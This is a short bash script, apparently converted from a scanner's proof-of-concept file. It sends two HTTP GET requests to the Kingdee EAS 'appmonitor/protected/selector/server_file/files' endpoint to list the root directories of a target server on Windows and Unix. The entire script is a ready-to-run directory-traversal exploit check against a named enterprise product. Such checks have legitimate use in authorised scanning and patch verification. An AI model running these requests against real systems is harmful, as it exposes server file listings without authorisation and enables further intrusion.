#!/bin/bash
# Converted from pocs\kingdee-eas-directory-traversal.yml


echo "Using ./bin/httpie.exe to run rule kingdee1..."
./bin/httpie.exe GET "$1/appmonitor/protected/selector/server_file/files?folder=C://&suffix="

echo "Using ./bin/httpie.exe to run rule kingdee2..."
./bin/httpie.exe GET "$1/appmonitor/protected/selector/server_file/files?folder=/&suffix="
